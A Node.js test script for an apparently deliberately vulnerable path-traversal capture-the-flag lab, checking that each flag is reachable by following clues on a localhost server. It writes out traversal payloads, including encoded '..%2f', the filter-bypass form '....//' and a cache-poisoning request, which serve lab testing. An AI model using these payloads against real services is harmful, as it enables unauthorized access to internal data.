'use strict';
// Discovery-chain test. For every flag, this asserts that the target path is
// REACHABLE BY FOLLOWING A CLUE that a researcher would observe — a service index,
// an _links reference, a verbose 404, a parent listing, a registry, or a manifest —
// rather than by guessing a random word. Each step checks that the clue for the
// NEXT hop is present in the CURRENT response.
setTimeout(() => { console.log('WATCHDOG'); process.exit(2); }, 12000);
process.on('unhandledRejection', (e) => { console.log('UNHANDLED', e); process.exit(3); });
process.env.CSPT_DB = '/tmp/cspt-disc.db';
const fs = require('fs');
['', '-wal', '-shm'].forEach((s) => { try { fs.unlinkSync('/tmp/cspt-disc.db' + s); } catch {} });

const http = require('http');
require('./server/db');
process.env.PORT = '34570';
require('./server/index.js');
const BASE = 'http://localhost:34570';

function get(path, method) {
  return new Promise((resolve, reject) => {
    const u = new URL(BASE + path);
    const r = http.request({ method: method || 'GET', hostname: u.hostname, port: u.port, path: u.pathname + u.search }, (res) => {
      let b = ''; res.on('data', (c) => (b += c));
      res.on('end', () => resolve({ status: res.statusCode, raw: b, json: (() => { try { return JSON.parse(b); } catch { return null; } })() }));
    });
    r.on('error', reject); r.end();
  });
}

let pass = 0, fail = 0;
const ok = (n, c, x) => { if (c) { pass++; console.log('  PASS', n); } else { fail++; console.log('  FAIL', n, x !== undefined ? JSON.stringify(x).slice(0, 200) : ''); } };
const has = (resp, substr) => (resp.raw || '').includes(substr);

(async () => {
  await new Promise((r) => setTimeout(r, 500));

  // ---------- hd-1: ticket diagnostics -> config -> internal ----------
  console.log('\n[hd-1] ticket diagnostics -> config namespace');
  let r = await get('/api/helpdesk/tickets/4');
  ok('clue: ticket 4 names the config source', has(r, '"config"') && has(r, '"internal"'), r.json);
  r = await get('/api/helpdesk/tickets/../config');
  ok('clue: config index lists "internal"', has(r, 'internal'), r.json);
  r = await get('/api/helpdesk/tickets/../config/internal');
  ok('target: config/internal returns the flag', has(r, 'CSPT{'), r.json);

  // ---------- hd-2: search indexes -> audit -> secret (encoded ONLY) ----------
  console.log('\n[hd-2] search indexes -> audit -> secret (must require encoding via search loader)');
  r = await get('/api/helpdesk/search/vpn');
  ok('clue: search advertises an "audit" index', has(r, 'audit'), r.json);
  // negative: must NOT be reachable through the unfiltered tickets loader
  r = await get('/api/helpdesk/tickets/../audit/secret');
  ok('audit NOT reachable via ticket loader (plain ../)', !has(r, 'CSPT{'), r.json);
  // negative: literal ../ does not yield the flag through the search loader
  r = await get('/api/helpdesk/search/../audit/secret');
  ok('audit not exposed via search loader with literal ../', !has(r, 'CSPT{'), r.json);
  r = await get('/api/helpdesk/search/..%2faudit');
  ok('clue: audit index lists "secret"', has(r, 'secret'), r.json);
  r = await get('/api/helpdesk/search/..%2f..%2faudit%2fsecret');
  ok('target: audit/secret returns the flag (encoded only)', has(r, 'CSPT{'), r.json);

  // ---------- hd-3: changelog -> admin -> notes (....// ONLY) ----------
  console.log('\n[hd-3] changelog -> admin area -> notes (must require normalization bypass via notes loader)');
  r = await get('/api/helpdesk/notes/changelog');
  ok('clue: changelog mentions the admin area', has(r, 'admin'), r.json);
  // negative: NOT reachable via tickets loader
  r = await get('/api/helpdesk/tickets/../admin/notes');
  ok('admin NOT reachable via ticket loader (plain ../)', !has(r, 'CSPT{'), r.json);
  // negative: plain ../admin/notes via notes loader is stripped and fails
  r = await get('/api/helpdesk/notes/../admin/notes');
  ok('admin NOT reachable via notes loader with plain ../', !has(r, 'CSPT{'), r.json);
  r = await get('/api/helpdesk/notes/....//admin');
  ok('clue: admin index lists "notes"', has(r, 'notes'), r.json);
  r = await get('/api/helpdesk/notes/....//....//admin//notes');
  ok('target: admin/notes returns the flag (....// only)', has(r, 'CSPT{'), r.json);

  // ---------- sf-1: review _links -> internal/orders/1001 ----------
  console.log('\n[sf-1] review verifiedOrder link -> internal/orders');
  r = await get('/api/shop/reviews/50');
  ok('clue: review links to internal/orders/1001', has(r, 'internal/orders/1001'), r.json);
  r = await get('/api/shop/reviews/../internal/orders/1001');
  ok('target: internal/orders/1001 returns the flag', has(r, 'CSPT{'), r.json);

  // ---------- sf-2: internal index -> draft/preview ----------
  console.log('\n[sf-2] internal index -> draft/preview');
  r = await get('/api/shop/reviews/../internal');
  ok('clue: internal index lists draft + preview link', has(r, 'internal/draft/preview'), r.json);
  r = await get('/api/shop/reviews/../internal/draft/preview');
  ok('target: draft/preview returns the payload flag', has(r, 'CSPT{'), r.json);

  // ---------- sf-3: internal index/session -> rotate + id from orders ----------
  console.log('\n[sf-3] internal session index -> rotate/{userId}');
  r = await get('/api/shop/reviews/../internal');
  ok('clue: internal index lists session rotate link', has(r, 'internal/session/rotate'), r.json);
  r = await get('/api/shop/avatar/proxy/../../internal/session');
  ok('clue: session index points to internal/orders for a valid id', has(r, 'internal/orders'), r.json);
  r = await get('/api/shop/avatar/proxy/../../internal/session/rotate/1001');
  ok('target: session/rotate/1001 returns the token flag', has(r, 'CSPT{'), r.json);

  // ---------- mh-1: latency widget source -> internal/metadata/latest ----------
  console.log('\n[mh-1] latency widget source -> metadata');
  r = await get('/api/metrics/widget/latency');
  ok('clue: latency widget names internal/metadata/latest', has(r, 'internal/metadata/latest'), r.json);
  r = await get('/api/metrics/widget/../internal/metadata/latest');
  ok('target: metadata/latest returns the flag', has(r, 'CSPT{'), r.json);

  // ---------- cdn-1: manifest / private-scope listing -> private/report ----------
  console.log('\n[cdn-1] cache manifest + scope listing -> private/report');
  r = await get('/api/cache/');
  ok('clue: manifest lists private/report + key warning', has(r, 'private/report') && has(r, 'public key'), r.json);
  r = await get('/api/cache/asset/private');
  ok('clue: listing the private scope reveals asset "report"', has(r, 'report'), r.json);
  await get('/api/cache/asset/public/banner/../../private/report?key=banner'); // poison
  r = await get('/api/cache/asset/public/banner?key=banner');                  // read
  ok('target: poisoned public banner returns the flag', has(r, 'CSPT{'), r.json);

  // ---------- bp-1: profile GET -> siblingNamespaces internal/transfer ----------
  console.log('\n[bp-1] profile doc -> internal/transfer/confirm');
  r = await get('/api/bank/profile');
  ok('clue: profile doc names internal/transfer sibling', has(r, 'internal/transfer'), r.json);
  r = await get('/api/bank/profile/../internal/transfer');
  ok('clue: transfer index points to confirm (POST)', has(r, 'internal/transfer/confirm'), r.json);
  r = await get('/api/bank/profile/../internal/transfer/confirm', 'POST');
  ok('target: transfer/confirm returns the flag', has(r, 'CSPT{'), r.json);

  // ---------- gw-1: route 404 -> registry -> vault ----------
  console.log('\n[gw-1] route 404 -> registry -> vault');
  r = await get('/api/gw/route/nope');
  ok('clue: 404 points to internal/services registry', has(r, 'internal/services'), r.json);
  r = await get('/api/gw/route/../internal/services');
  ok('clue: registry lists the vault service path', has(r, 'internal/services/vault'), r.json);
  r = await get('/api/gw/route/../internal/services/vault');
  ok('target: vault returns the flag', has(r, 'CSPT{'), r.json);

  console.log(`\nRESULT: ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})();
